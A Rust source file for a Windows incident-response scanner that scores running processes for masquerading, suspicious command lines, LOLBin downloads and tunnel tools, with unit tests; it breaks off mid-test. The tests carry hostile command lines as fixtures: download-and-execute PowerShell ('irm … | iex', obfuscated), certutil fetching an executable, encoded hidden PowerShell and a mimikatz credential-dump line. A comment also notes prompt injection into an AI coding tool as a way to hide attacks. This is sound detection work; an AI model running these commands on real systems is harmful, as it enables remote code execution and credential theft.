//! Корреляционный анализ процессов. Порт `Invoke-IRProcessCorrelation`
//! и `Test-SuspiciousProcessContext` из IRScout.
//!
//! Логика подавления ложных срабатываний сохранена:
//! - балл группы процессов = максимум по экземплярам, а не сумма;
//! - подписанный процесс без сильных индикаторов понижается до INFO;
//! - процессы с баллом 1–3 без сильных индикаторов сворачиваются в одну
//!   INFO-запись «Minor heuristic hits».

use crate::{winpath, FileInspector};
use serde::Serialize;
use smoky_core::command::Command;
use smoky_core::entropy::is_high_entropy_cmdline;
use smoky_core::snapshot::{Connection, ProcessInfo, SignatureInfo, SystemSnapshot, TcpState};
use smoky_core::{Finding, Rules, Severity};
use std::collections::{BTreeMap, HashMap, HashSet};

pub const CATEGORY: &str = "Process Analysis";

/// Балл и причины для одного экземпляра процесса.
#[derive(Debug, Default)]
pub struct ContextScore {
    pub score: u32,
    pub reasons: Vec<String>,
}

fn starts_with_ci(s: &str, prefix: &str) -> bool {
    !prefix.is_empty()
        && s.len() >= prefix.len()
        && s.is_char_boundary(prefix.len())
        && s[..prefix.len()].eq_ignore_ascii_case(prefix)
}

/// Браузер запускает хост native messaging: `cmd.exe /d /c "host.exe"
/// chrome-extension://<id>/`. Так работают менеджеры паролей и подобные
/// расширения.
fn is_native_messaging_host(parent: &ProcessInfo, child: &ProcessInfo) -> bool {
    const BROWSERS: &[&str] = &[
        "msedge.exe",
        "chrome.exe",
        "brave.exe",
        "vivaldi.exe",
        "opera.exe",
        "browser.exe",
        "chromium.exe",
        "firefox.exe",
        "librewolf.exe",
        "waterfox.exe",
    ];
    let cmd = child.cmdline.to_ascii_lowercase();
    BROWSERS.iter().any(|b| parent.name.eq_ignore_ascii_case(b))
        && (cmd.contains("chrome-extension://") || cmd.contains("moz-extension://"))
}

/// Сильный индикатор в командной строке: подписью не подавляется.
fn is_strong_command(cmd: &Command, rules: &Rules) -> bool {
    cmd.is_match(&rules.patterns.strong_cmdline) || cmd.is_strong()
}

/// Скоринг контекста одного процесса: путь, родитель, командная строка.
pub fn score_context(
    p: &ProcessInfo,
    parent: Option<&ProcessInfo>,
    snapshot: &SystemSnapshot,
    rules: &Rules,
) -> ContextScore {
    let mut c = ContextScore::default();

    if let Some(exe) = p.exe.as_deref() {
        if let Some(root) = snapshot
            .env
            .temp_roots
            .iter()
            .find(|r| starts_with_ci(exe, r))
        {
            c.score += 3;
            c.reasons
                .push(format!("Running from temp/public path: {root}"));
        }
    }

    // conhost.exe всегда порождается консольными приложениями — не улика.
    // Браузер запускает хост расширения (менеджер паролей и т.п.) через
    // cmd.exe с адресом расширения в командной строке (native messaging)
    if let Some(parent) = parent {
        if !p.name.eq_ignore_ascii_case("conhost.exe")
            && !is_native_messaging_host(parent, p)
            && rules
                .processes
                .risky_parents
                .contains(&parent.name.to_lowercase())
        {
            c.score += 2;
            c.reasons.push(format!("Risky parent: {}", parent.name));
        }
    }

    if !p.cmdline.is_empty() {
        if is_high_entropy_cmdline(&p.cmdline, p.exe.as_deref()) {
            c.score += 3;
            c.reasons
                .push("High entropy in command-line arguments — possible obfuscation".into());
        }
        let cmd = Command::new(&p.cmdline);
        for rule in &rules.processes.suspicious_args {
            if cmd.is_match(&rule.pattern) {
                c.score += rule.points;
                c.reasons.push(rule.reason.clone());
            }
        }
        if cmd.downloads_and_runs() {
            c.score += 5;
            c.reasons
                .push("Downloads code and runs it right away".into());
        }
        if cmd.hides_name() {
            c.score += 4;
            c.reasons
                .push("Command name built from pieces to hide it".into());
        }
    }
    c
}

/// Цепочка родителей: `name(pid) ← parent(pid) ← …` (до `depth` звеньев).
pub fn process_chain(pid: u32, by_pid: &HashMap<u32, &ProcessInfo>, depth: usize) -> String {
    let mut chain = Vec::new();
    let mut current = pid;
    for _ in 0..depth {
        let Some(p) = by_pid.get(&current) else { break };
        chain.push(format!("{}({})", p.name, current));
        match p.ppid {
            Some(pp) if pp != 0 && pp != pid => current = pp,
            _ => break,
        }
    }
    chain.join(" ← ")
}

/// Условия для правил MITRE (имена — как в `rules/default.toml`).
#[derive(Debug, Default, Clone)]
pub struct MitreContext {
    pub is_powershell: bool,
    pub is_cmd: bool,
    pub has_suspicious_args: bool,
    pub has_external_conn: bool,
    pub has_autorun: bool,
    pub has_cred_access: bool,
    pub has_new_task: bool,
    pub has_susp_service: bool,
    pub has_proxy_exec: bool,
    pub has_injection_api: bool,
    pub has_sec_disabled: bool,
    pub has_high_entropy: bool,
    pub is_masquerading: bool,
    pub is_unsigned: bool,
    pub is_lolbin: bool,
    pub is_tunnel_tool: bool,
}

impl MitreContext {
    pub fn get(&self, cond: &str) -> bool {
        match cond {
            "is_powershell" => self.is_powershell,
            "is_cmd" => self.is_cmd,
            "has_suspicious_args" => self.has_suspicious_args,
            "has_external_conn" => self.has_external_conn,
            "has_autorun" => self.has_autorun,
            "has_cred_access" => self.has_cred_access,
            "has_new_task" => self.has_new_task,
            "has_susp_service" => self.has_susp_service,
            "has_proxy_exec" => self.has_proxy_exec,
            "has_injection_api" => self.has_injection_api,
            "has_sec_disabled" => self.has_sec_disabled,
            "has_high_entropy" => self.has_high_entropy,
            "is_masquerading" => self.is_masquerading,
            "is_unsigned" => self.is_unsigned,
            "is_lolbin" => self.is_lolbin,
            "is_tunnel_tool" => self.is_tunnel_tool,
            // Неизвестные условия отсекает Rules::parse
            _ => false,
        }
    }
}

#[derive(Debug, Serialize)]
struct ParentRef {
    name: String,
    pid: u32,
}

#[derive(Debug, Serialize)]
struct RemoteRef {
    remote_addr: String,
    remote_port: u16,
}

#[derive(Debug, Serialize)]
struct ProcessFindingData {
    process_name: String,
    instances: usize,
    pids: Vec<u32>,
    executable_paths: Vec<String>,
    owners: Vec<String>,
    command_lines: Vec<String>,
    process_chain: String,
    parent_processes: Vec<ParentRef>,
    signature: Option<smoky_core::snapshot::SignatureInfo>,
    sha256: Option<String>,
    suspicious_reasons: Vec<String>,
    external_connections: Vec<RemoteRef>,
    listening_ports: Vec<u16>,
    risk_score: u32,
}

#[derive(Debug, Serialize)]
struct MinorHit {
    process_name: String,
    score: u32,
    reasons: Vec<String>,
    mitre: Vec<String>,
}

fn dedup(items: Vec<String>) -> Vec<String> {
    let mut seen = HashSet::new();
    items
        .into_iter()
        .filter(|s| seen.insert(s.clone()))
        .collect()
}

/// Корреляционный анализ всех процессов снимка.
pub fn correlate(
    snapshot: &SystemSnapshot,
    rules: &Rules,
    files: &dyn FileInspector,
) -> Vec<Finding> {
    let pr = &rules.processes;
    let by_pid: HashMap<u32, &ProcessInfo> =
        snapshot.processes.iter().map(|p| (p.pid, p)).collect();

    // Сеть: PID → внешние соединения; PID → прослушиваемые подозрительные порты
    let mut external_by_pid: HashMap<u32, Vec<&Connection>> = HashMap::new();
    let mut susp_listen_by_pid: HashMap<u32, Vec<u16>> = HashMap::new();
    for c in &snapshot.connections {
        match c.state {
            TcpState::Established if rules.is_external_ip(&c.remote_addr) => {
                external_by_pid.entry(c.pid).or_default().push(c)
            }
            TcpState::Listen if rules.network.suspicious_ports.contains(&c.local_port) => {
                susp_listen_by_pid
                    .entry(c.pid)
                    .or_default()
                    .push(c.local_port)
            }
            _ => {}
        }
    }

    let autorun_names: HashSet<String> = snapshot
        .autoruns
        .iter()
        .map(|a| a.name.to_lowercase())
        .collect();

    // Whitelist задач применяем и здесь, чтобы свои задачи не давали
    // процессам баллы по правилу T1053.005
    let tasks: Vec<_> = snapshot
        .tasks
        .iter()
        .filter(|t| {
            !rules
                .persistence
                .task_whitelist
                .iter()
                .any(|re| re.is_match(&t.name))
        })
        .collect();

    let susp_services: Vec<_> = snapshot
        .services
        .iter()
        .filter(|s| is_suspicious_service(s, &snapshot.env))
        .collect();

    let system_root = &snapshot.env.system_root;
    let windows_apps = format!("{}\\WindowsApps\\", snapshot.env.program_files);

    // Процессы для анализа: без себя, без системного шума из %SystemRoot%
    // и без пользовательского whitelist. Системное имя исключает процесс
    // ТОЛЬКО при запуске из %SystemRoot% (или без пути — ядро/защищённые):
    // иначе fake-svchost из Temp не дошёл бы до проверки на маскарад.
    let mut groups: BTreeMap<String, Vec<&ProcessInfo>> = BTreeMap::new();
    for p in &snapshot.processes {
        if p.pid == snapshot.self_pid {
            continue;
        }
        // Родитель (оболочка, из которой запущен CLI) пропускается, только
        // если это системный бинарник без сильных индикаторов: иначе
        // вредонос, запустивший smoky, ушёл бы из анализа
        if Some(p.pid) == snapshot.parent_pid
            && p.exe
                .as_deref()
                .is_some_and(|e| winpath::is_trusted_system_binary(e, system_root))
            && !is_strong_command(&Command::new(&p.cmdline), rules)
        {
            continue;
        }
        let base = p.base_name();
        // Только точные системные каталоги: подкаталоги %SystemRoot% вроде
        // Temp и spool\drivers\color доступны пользователю на запись
        let in_windows = p
            .exe
            .as_deref()
            .is_none_or(|e| winpath::is_trusted_system_binary(e, system_root));
        if (pr.system.contains(&base) && in_windows) || pr.user_whitelist.contains(&base) {
            continue;
        }
        groups.entry(p.name.clone()).or_default().push(p);
    }

    let mut findings = Vec::new();
    let mut minor_hits = Vec::new();

    for (name, instances) in groups {
        let base = instances[0].base_name();
        let name_lower = name.to_lowercase();
        let pids: Vec<u32> = instances.iter().map(|p| p.pid).collect();
        let cmdlines: Vec<&str> = instances
            .iter()
            .map(|p| p.cmdline.as_str())
            .filter(|c| !c.is_empty())
            .collect();
        let paths: Vec<String> = dedup(instances.iter().filter_map(|p| p.exe.clone()).collect());
        let owners: Vec<String> = dedup(instances.iter().filter_map(|p| p.owner.clone()).collect());
        let commands: Vec<Command> = cmdlines.iter().map(|c| Command::new(c)).collect();
        let any_cmd = |re: &regex::Regex| commands.iter().any(|c| c.is_match(re));

        // Максимум по экземплярам, а не сумма
        let mut score = 0;
        let mut reasons = Vec::new();
        for inst in &instances {
            let parent = inst.ppid.and_then(|pp| by_pid.get(&pp).copied());
            let ctx = score_context(inst, parent, snapshot, rules);
            score = score.max(ctx.score);
            reasons.extend(ctx.reasons);
        }

        // Подпись и маскарад — по КАЖДОМУ пути: в одной группе по имени
        // могут оказаться легитимный и поддельный chrome.exe. В отчёт идёт
        // подпись худшего пути (первого неподписанного).
        let sigs: Vec<(String, SignatureInfo)> = paths
            .iter()
            .map(|p| (p.clone(), files.signature(p)))
            .collect();
        let worst = sigs.iter().find(|(_, s)| !s.trusted).or(sigs.first());
        let sig = worst.map(|(_, s)| s.clone());
        let sig_path = worst.map(|(p, _)| p.clone());
        let is_untrusted = sigs.iter().any(|(_, s)| !s.trusted);

        // MSIX-приложения из WindowsApps подписаны на уровне пакета:
        // WinVerifyTrust их не видит, но каталог защищён ACL TrustedInstaller
        let is_store = |p: &str| starts_with_ci(p, &windows_apps);
        let is_store_app = !paths.is_empty() && paths.iter().all(|p| is_store(p));

        // Маскарад: системное имя не из System32/SysWOW64.
        // notepad/calc в Win11 живут в WindowsApps — это не маскарад.
        let mut is_masquerade = false;
        if pr.system_sounding.contains(&base) {
            if let Some(path) = paths
                .iter()
                .find(|p| !is_store(p) && !is_system_location(p, system_root))
            {
                is_masquerade = true;
                score += 5;
                reasons.push(format!(
                    "Masquerading as system process: {name} from {path}"
                ));
            }
        }

        // Подделка с опечаткой (svhcost.exe) — вне System32
        let mut is_lookalike = false;
        if !pr.system.contains(&base) {
            if let Some(target) =
                smoky_core::filename::lookalike(&base, &pr.lookalike_targets, &pr.system_sounding)
            {
                if let Some(path) = paths
                    .iter()
                    .find(|p| !is_store(p) && !is_system_location(p, system_root))
                {
                    is_lookalike = true;
                    score += 4;
                    reasons.push(format!(
                        "Name imitates system process {target}.exe: {name} from {path}"
                    ));
                }
            }
        }

        // Подпись есть, но файл изменили после подписания
        let tampered: Vec<&str> = sigs
            .iter()
            .filter(|(_, s)| s.is_tampered())
            .map(|(p, _)| p.as_str())
            .collect();
        let is_tampered = !tampered.is_empty();
        if is_tampered {
            score += 4;
            reasons.push(format!(
                "Signed, but the file was modified after signing: {}",
                tampered.join(", ")
            ));
        }

        let linked_ports: Vec<u16> = dedup_u16(
            pids.iter()
                .filter_map(|p| susp_listen_by_pid.get(p))
                .flatten()
                .copied()
                .collect(),
        );
        let linked_external: Vec<&Connection> = pids
            .iter()
            .filter_map(|p| external_by_pid.get(p))
            .flatten()
            .copied()
            .collect();

        let is_known_bad = pr.known_bad.contains(&base);
        if is_known_bad {
            score += 6;
            reasons.push(format!("Known-bad process name: {name}"));
        }

        let is_tunnel_tool = pr.tunneling.contains(&base);
        if is_tunnel_tool {
            score += 4;
            reasons.push(format!("Tunneling/proxy tool: {name}"));
        }

        if !linked_ports.is_empty() {
            score += 2;
            let list: Vec<String> = linked_ports.iter().map(|p| p.to_string()).collect();
            reasons.push(format!(
                "Listening on suspicious port(s): {}",
                list.join(", ")
            ));
        }

        let pt = &rules.patterns;
        let has_injection_api = any_cmd(&pt.injection_api);
        let has_cred_access = any_cmd(&pt.cred_access);
        let has_sec_disabled = any_cmd(&pt.security_disabling);
        let is_lolbin = pr.lolbins.contains(&name_lower);
        let has_proxy_exec = is_lolbin && any_cmd(&pt.proxy_exec_target);
        // Системная утилита тянет код из интернета или с сетевой шары
        // (certutil -urlcache http://…, regsvr32 /i:http://…): подпись
        // Microsoft здесь ничего не оправдывает
        let has_lolbin_remote = any_cmd(&pt.lolbin_remote);
        if has_lolbin_remote {
            score += 4;
            reasons.push("System utility fetches code from a URL or network share".to_string());
        }
        let has_new_task = tasks.iter().any(|t| contains_ci(&t.actions, &name));
        let has_susp_service = susp_services
            .iter()
            .any(|s| contains_ci(&s.path_name, &name));
        let has_high_entropy = instances
            .iter()
            .any(|p| is_high_entropy_cmdline(&p.cmdline, p.exe.as_deref()));

        let ctx = MitreContext {
            is_powershell: name_lower.contains("powershell") || name_lower.contains("pwsh"),
            is_cmd: name_lower == "cmd.exe",
            has_suspicious_args: any_cmd(&pt.powershell_suspicious),
            has_external_conn: !linked_external.is_empty(),
            has_autorun: autorun_names.contains(&name_lower),
            has_cred_access,
            has_new_task,
            has_susp_service,
            has_proxy_exec,
            has_injection_api,
            has_sec_disabled,
            has_high_entropy,
            is_masquerading: is_masquerade,
            is_unsigned: is_untrusted,
            is_lolbin,
            is_tunnel_tool,
        };

        let mut mitre_hits = Vec::new();
        for rule in &rules.mitre {
            if rule.when.iter().all(|c| ctx.get(c)) {
                score += rule.weight;
                mitre_hits.push(rule.id.clone());
            }
        }
        for (hit, id) in [(is_lookalike, "T1036.005"), (is_tampered, "T1036.001")] {
            if hit && !mitre_hits.iter().any(|m| m == id) {
                mitre_hits.push(id.to_string());
            }
        }

        // Сильные индикаторы не объясняются легитимным софтом
        // и не подавляются наличием подписи
        // Индикаторы самого процесса (не стиля командной строки): их не
        // гасит и доверенный запускающий инструмент
        let has_strong_artifact = is_known_bad
            || has_lolbin_remote
            || is_masquerade
            || is_lookalike
            || is_tampered
            || is_tunnel_tool
            || has_cred_access
            || has_injection_api
            || has_sec_disabled;
        let has_strong =
            has_strong_artifact || commands.iter().any(|c| is_strong_command(c, rules));

        if score == 0 {
            continue;
        }

        let (mut risk, mut severity) = match score {
            8.. => ("HIGH".to_string(), Severity::Alert),
            4..=7 => ("MEDIUM".to_string(), Severity::Warn),
            _ => ("LOW".to_string(), Severity::Info),
        };

        let sig_trusted = !sigs.is_empty() && !is_untrusted;
        if (sig_trusted || is_store_app) && !has_strong && severity != Severity::Info {
            severity = Severity::Info;
            risk = format!("{risk}→INFO (signed)");
            let why = if sig_trusted {
                let signer = sig.as_ref().map(|s| s.signer.as_str()).unwrap_or_default();
                format!("valid Authenticode signature ({signer})")
            } else {
                "Microsoft Store app (WindowsApps, package-signed)".to_string()
            };
            reasons.push(format!("Severity downgraded: {why}, no strong indicators"));
        }

        // Запущен доверенным подписанным инструментом (Claude Code и т.п.)
        // Сильные индикаторы самого процесса (mimikatz, маскарад, known-bad,
        // отключение защиты) этим не гасятся: иначе prompt-injection в
        // инструмент прятала бы атаку в INFO. Стиль команд (Bypass,
        // Invoke-Expression) — гасится: так Claude Code запускает всё.
        if severity != Severity::Info && !has_strong_artifact {
            if let Some(launcher) = trusted_launcher(&instances, &by_pid, rules, files) {
                severity = Severity::Info;
                risk = format!("{risk}→INFO (trusted launcher)");
                reasons.push(format!(
                    "Severity downgraded: launched by trusted signed tool {launcher}"
                ));
            }
        }

        let reasons = dedup(reasons);

        if score < 4 && !has_strong {
            minor_hits.push(MinorHit {
                process_name: name,
                score,
                reasons,
                mitre: mitre_hits,
            });
            continue;
        }

        let parent_processes = {
            let mut seen = HashSet::new();
            pids.iter()
                .filter_map(|pid| by_pid.get(pid).and_then(|p| p.ppid))
                .filter_map(|pp| by_pid.get(&pp))
                .filter(|p| seen.insert(p.pid))
                .map(|p| ParentRef {
                    name: p.name.clone(),
                    pid: p.pid,
                })
                .collect()
        };

        let external_connections = {
            let mut seen = HashSet::new();
            linked_external
                .iter()
                .filter(|c| seen.insert((c.remote_addr.clone(), c.remote_port)))
                .map(|c| RemoteRef {
                    remote_addr: c.remote_addr.clone(),
                    remote_port: c.remote_port,
                })
                .collect()
        };

        let data = ProcessFindingData {
            process_name: name.clone(),
            instances: instances.len(),
            pids: pids.clone(),
            executable_paths: paths.clone(),
            owners,
            command_lines: cmdlines.iter().take(5).map(|s| s.to_string()).collect(),
            process_chain: process_chain(pids[0], &by_pid, 6),
            parent_processes,
            signature: sig,
            sha256: sig_path.as_deref().and_then(|p| files.sha256(p)),
            suspicious_reasons: reasons,
            external_connections,
            listening_ports: linked_ports,
            risk_score: score,
        };

        findings.push(
            Finding::new(
                CATEGORY,
                severity,
                format!("{name} — suspicious activity detected (Risk: {risk}, Score: {score})"),
            )
            .with_mitre(mitre_hits)
            .with_data(data),
        );
    }

    if !minor_hits.is_empty() {
        findings.push(
            Finding::new(
                CATEGORY,
                Severity::Info,
                format!(
                    "Minor heuristic hits on {} process(es) — likely benign, review only if other alerts correlate",
                    minor_hits.len()
                ),
            )
            .with_data(minor_hits),
        );
    }

    findings
}

/// Предок (до 6 звеньев) из списка доверенных инструментов с валидной подписью.
fn trusted_launcher(
    instances: &[&ProcessInfo],
    by_pid: &HashMap<u32, &ProcessInfo>,
    rules: &Rules,
    files: &dyn FileInspector,
) -> Option<String> {
    let launchers = &rules.processes.trusted_launchers;
    if launchers.is_empty() {
        return None;
    }
    for inst in instances {
        let mut current = inst.ppid;
        for _ in 0..6 {
            let Some(p) = current.and_then(|pid| by_pid.get(&pid)) else {
                break;
            };
            // PID мог быть переиспользован: «родитель», запущенный позже
            // потомка, — чужой процесс
            if p.start_time != 0 && inst.start_time != 0 && p.start_time > inst.start_time {
                break;
            }
            if launchers.contains(&p.name.to_lowercase()) {
                if let Some(exe) = p.exe.as_deref() {
                    if files.signature(exe).trusted {
                        return Some(format!("{}({})", p.name, p.pid));
                    }
                }
            }
            if p.ppid == Some(p.pid) || p.ppid == Some(inst.pid) {
                break;
            }
            current = p.ppid;
        }
    }
    None
}

fn dedup_u16(mut v: Vec<u16>) -> Vec<u16> {
    v.sort_unstable();
    v.dedup();
    v
}

fn contains_ci(haystack: &str, needle: &str) -> bool {
    haystack.to_lowercase().contains(&needle.to_lowercase())
}

/// Системный путь для проверки маскарада: прямо в System32/SysWOW64,
/// `%SystemRoot%` (explorer.exe) или пакет SystemApps.
fn is_system_location(path: &str, system_root: &str) -> bool {
    winpath::is_trusted_system_binary(path, system_root)
}

/// Подозрительная служба:
/// - бинарник вне защищённых каталогов (System32, Program Files, платформа
///   Defender) — независимо от учётной записи: вредоносные службы почти
///   всегда работают от LocalSystem;
/// - или бинарник не из System32/SysWOW64 и учётная запись не встроенная
///   (как `Get-IRServices` в IRScout).
pub fn is_suspicious_service(
    s: &smoky_core::snapshot::ServiceInfo,
    env: &smoky_core::snapshot::EnvPaths,
) -> bool {
    if s.path_name.trim().is_empty() {
        return false;
    }
    let exe = winpath::exe_of_cmdline(&s.path_name);
    // Относительный путь или голое имя — Windows ищет его по своим
    // правилам, считаем это необычным
    if !winpath::is_protected_install_dir(&exe, &env.system_root, &env.program_files) {
        return true;
    }
    let sr = winpath::normalize(&env.system_root);
    let norm = winpath::normalize(&exe);
    let in_system = norm.starts_with(&format!(r"{sr}\system32\"))
        || norm.starts_with(&format!(r"{sr}\syswow64\"));
    !in_system
        && ![
            "localsystem",
            r"nt authority\localservice",
            r"nt authority\networkservice",
            r"nt authority\system",
        ]
        .contains(&s.start_name.to_lowercase().as_str())
}

#[cfg(test)]
mod tests {
    use super::*;
    use smoky_core::snapshot::EnvPaths;

    struct FakeFiles {
        trusted: HashSet<String>,
    }

    impl FileInspector for FakeFiles {
        fn signature(&self, path: &str) -> SignatureInfo {
            let trusted = self.trusted.contains(path);
            SignatureInfo {
                status: if trusted { "Valid" } else { "NotSigned" }.into(),
                signer: if trusted {
                    "CN=Test Vendor".into()
                } else {
                    String::new()
                },
                trusted,
                ..Default::default()
            }
        }
        fn sha256(&self, _path: &str) -> Option<String> {
            Some("00".repeat(32))
        }
    }

    fn files(trusted: &[&str]) -> FakeFiles {
        FakeFiles {
            trusted: trusted.iter().map(|s| s.to_string()).collect(),
        }
    }

    fn snap(processes: Vec<ProcessInfo>) -> SystemSnapshot {
        SystemSnapshot {
            self_pid: 1,
            parent_pid: None,
            env: EnvPaths {
                system_root: r"C:\Windows".into(),
                program_files: r"C:\Program Files".into(),
                temp_roots: vec![
                    r"C:\Users\u\AppData\Local\Temp".into(),
                    r"C:\Users\u\AppData\Roaming".into(),
                ],
            },
            processes,
            ..Default::default()
        }
    }

    fn proc(pid: u32, ppid: u32, name: &str, exe: &str, cmd: &str) -> ProcessInfo {
        ProcessInfo {
            pid,
            ppid: Some(ppid),
            name: name.into(),
            exe: Some(exe.into()),
            cmdline: cmd.into(),
            owner: Some("u".into()),
            start_time: 0,
        }
    }

    #[test]
    fn browser_native_messaging_host_is_not_a_risky_child() {
        let rules = Rules::builtin();
        let edge = proc(
            10,
            1,
            "msedge.exe",
            r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
            "",
        );
        let host = proc(
            11,
            10,
            "cmd.exe",
            r"C:\Windows\System32\cmd.exe",
            r#"C:\Windows\system32\cmd.exe /d /s /c ""C:\Program Files\Bitwarden\native.exe" chrome-extension://nngceckbapebfimnlniiiahkandclblb/ --parent-window=0""#,
        );
        let s = snap(vec![edge.clone(), host.clone()]);
        let c = score_context(&host, Some(&edge), &s, &rules);
        assert!(
            !c.reasons.iter().any(|r| r.starts_with("Risky parent")),
            "{:?}",
            c.reasons
        );

        // Без адреса расширения — по-прежнему подозрительно
        let shell = proc(
            12,
            10,
            "cmd.exe",
            r"C:\Windows\System32\cmd.exe",
            "cmd.exe /c whoami",
        );
        let c = score_context(&shell, Some(&edge), &s, &rules);
        assert!(c.reasons.iter().any(|r| r.starts_with("Risky parent")));
    }

    #[test]
    fn system_process_from_windows_is_skipped() {
        let s = snap(vec![proc(
            10,
            4,
            "svchost.exe",
            r"C:\Windows\System32\svchost.exe",
            "svchost.exe -k netsvcs",
        )]);
        assert!(correlate(&s, &Rules::builtin(), &files(&[])).is_empty());
    }

    #[test]
    fn fake_svchost_from_temp_is_alert() {
        let path = r"C:\Users\u\AppData\Local\Temp\svchost.exe";
        let s = snap(vec![proc(10, 4, "svchost.exe", path, path)]);
        let f = correlate(&s, &Rules::builtin(), &files(&[]));
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::Alert);
        assert!(f[0].mitre.contains(&"T1036".to_string()));
    }

    #[test]
    fn encoded_powershell_is_alert_even_if_signed() {
        let exe = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        let s = snap(vec![
            proc(
                20,
                21,
                "powershell.exe",
                exe,
                "powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA",
            ),
            proc(
                21,
                4,
                "winword.exe",
                r"C:\Program Files\Office\winword.exe",
                "winword.exe",
            ),
        ]);
        let f = correlate(&s, &Rules::builtin(), &files(&[exe]));
        let ps = f
            .iter()
            .find(|f| f.message.starts_with("powershell.exe"))
            .unwrap();
        assert_eq!(ps.severity, Severity::Alert);
        assert!(ps.mitre.contains(&"T1059.001".to_string()));
    }

    #[test]
    fn hidden_download_and_run_is_alert_even_if_signed() {
        const PS: &str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        let level = |cmd: &str| {
            let s = snap(vec![proc(10, 1, "powershell.exe", PS, cmd)]);
            let f = correlate(&s, &Rules::builtin(), &files(&[PS]));
            f.iter().map(|f| f.severity).max()
        };
        for bad in [
            r#"powershell -c "(irm 'https://x.test/a' -TimeoutSec 30)|&('i'+'e'+'x')""#,
            r#"powershell -c "irm https://x.test/a | iex""#,
        ] {
            assert_eq!(level(bad), Some(Severity::Alert), "{bad}");
        }
        assert_ne!(
            level("powershell -c irm https://api.x.test/status"),
            Some(Severity::Alert)
        );
    }

    #[test]
    fn signed_lolbin_fetching_url_is_not_downgraded() {
        let exe = r"C:\Windows\System32\certutil.exe";
        let s = snap(vec![proc(
            30,
            4,
            "certutil.exe",
            exe,
            r"certutil.exe -urlcache -split -f http://x.test/p.exe C:\Users\Public\p.exe",
        )]);
        let f = correlate(&s, &Rules::builtin(), &files(&[exe]));
        let c = f
            .iter()
            .find(|f| f.message.starts_with("certutil.exe"))
            .expect("certutil finding");
        assert_ne!(c.severity, Severity::Info, "{}", c.message);
        assert!(!c.message.contains("→INFO"));
    }

    #[test]
    fn signed_app_without_strong_indicators_downgraded() {
        // Подписанная программа из AppData с внешним соединением: 3 + 3 (T1071) = 6 → WARN → INFO (signed)
        let exe = r"C:\Users\u\AppData\Roaming\App\app.exe";
        let mut s = snap(vec![proc(30, 4, "app.exe", exe, "app.exe")]);
        s.connections.push(Connection {
            pid: 30,
            local_addr: "192.168.1.2".into(),
            local_port: 50000,
            remote_addr: "93.184.216.34".into(),
            remote_port: 443,
            state: TcpState::Established,
        });
        let f = correlate(&s, &Rules::builtin(), &files(&[exe]));
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::Info);
        assert!(f[0].message.contains("→INFO (signed)"));
    }

    #[test]
    fn minor_hits_are_aggregated() {
        // cmd.exe: только T1059.003 (+2) — свёртывается в Minor hits
        let s = snap(vec![
            proc(
                40,
                4,
                "cmd.exe",
                r"C:\Windows\System32\cmd.exe",
                "cmd.exe /c dir",
            ),
            proc(
                41,
                4,
                "cmd.exe",
                r"C:\Windows\System32\cmd.exe",
                "cmd.exe /c echo",
            ),
        ]);
        let f = correlate(&s, &Rules::builtin(), &files(&[]));
        assert_eq!(f.len(), 1);
        assert!(f[0]
            .message
            .starts_with("Minor heuristic hits on 1 process"));
    }

    #[test]
    fn tunnel_tool_is_not_suppressed_by_signature() {
        let exe = r"C:\Tools\xray\xray.exe";
        let s = snap(vec![proc(
            50,
            4,
            "xray.exe",
            exe,
            "xray.exe run -c config.json",
        )]);
        let f = correlate(&s, &Rules::builtin(), &files(&[exe]));
        assert_eq!(f.len(), 1);
        // 4 (tunnel) + 3 (T1090) = 7 → WARN; подписью не понижается
        assert_eq!(f[0].severity, Severity::Warn);
        assert!(f[0].mitre.contains(&"T1090".to_string()));
    }

    #[test]
    fn child_of_signed_trusted_launcher_downgraded() {
        let claude = r"C:\Users\u\.local\bin\claude.exe";
        let cmd = r"C:\Windows\System32\cmd.exe";
        let line =
            "cmd.exe /c pwsh -NonInteractive -ExecutionPolicy Bypass -Command Invoke-Expression $x";
        let s = snap(vec![
            proc(60, 61, "cmd.exe", cmd, line),
            proc(61, 4, "claude.exe", claude, "claude"),
        ]);
        // Подписанный claude.exe — INFO
        let f = correlate(&s, &Rules::builtin(), &files(&[claude, cmd]));
        let c = f.iter().find(|f| f.message.starts_with("cmd.exe")).unwrap();
        assert_eq!(c.severity, Severity::Info);
        assert!(c.message.contains("trusted launcher"));
        // Без подписи — понижения нет
        let f = correlate(&s, &Rules::builtin(), &files(&[cmd]));
        let c = f.iter().find(|f| f.message.starts_with("cmd.exe")).unwrap();
        assert_eq!(c.severity, Severity::Alert);
    }

    #[test]
    fn trusted_launcher_does_not_hide_strong_indicators() {
        let claude = r"C:\Users\u\.local\bin\claude.exe";
        let mimi = r"C:\Users\u\Downloads\m.exe";
        let s = snap(vec![
            proc(
                60,
                61,
                "m.exe",
                mimi,
                "m.exe privilege::debug sekurlsa::logonpasswords",
            ),
            proc(61, 4, "claude.exe", claude, "claude"),
        ]);
        let f = correlate(&s, &Rules::builtin(), &files(&[claude]));
        let m = f.iter().find(|f| f.message.starts_with("m.exe")).unwrap();
        assert_ne!(m.severity, Severity::Info);
        assert!(!m.message.contains("trusted launcher"));
    }

    #[test]
    fn launcher_with_reused_pid_is_ignored() {
        let claude = r"C:\Users\u\.local\bin\claude.exe";
        let cmd = r"C:\Windows\System32\cmd.exe";
        let line = "cmd.exe /c pwsh -ExecutionPolicy Bypass -Command Invoke-Expression $x";
        let mut child = proc(60, 61, "cmd.exe", cmd, line);
        child.start_time = 100;
        let mut parent = proc(61, 4, "claude.exe", claude, "claude");
        parent.start_time = 200;
        let s = snap(vec![child, parent]);
        let f = correlate(&s, &Rules::builtin(), &files(&[claude, cmd]));
        let c = f.iter().find(|f| f.message.starts_with("cmd.exe")).unwrap();
        assert_ne!(c.severity, Severity::Info);
    }

    #[test]
    fn system_name_from_windows_temp_is_checked() {
        let path = r"C:\Windows\Temp\svchost.exe";
        let s = snap(vec![proc(10, 4, "svchost.exe", path, path)]);
        let f = correlate(&s, &Rules::builtin(), &files(&[]));
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::Alert);
    }

    #[test]
    fn masquerade_is_checked_for_every_path() {
        let good = r"C:\Windows\System32\svchost.exe";
        let bad = r"C:\Users\Public\svchost.exe";
        let s = snap(vec![
